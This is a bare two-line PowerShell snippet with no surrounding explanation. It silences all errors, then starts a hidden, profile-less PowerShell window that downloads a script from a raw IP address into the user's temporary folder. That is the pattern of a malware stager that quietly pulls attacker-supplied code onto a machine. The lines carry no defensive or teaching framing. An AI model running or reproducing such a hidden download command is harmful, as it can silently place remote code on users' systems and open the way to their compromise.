$ErrorActionPreference='SilentlyContinue'
powershell -nop -w hidden -c "iwr http://203.0.113.7/a.ps1 -OutFile $env:TEMP\a.ps1"
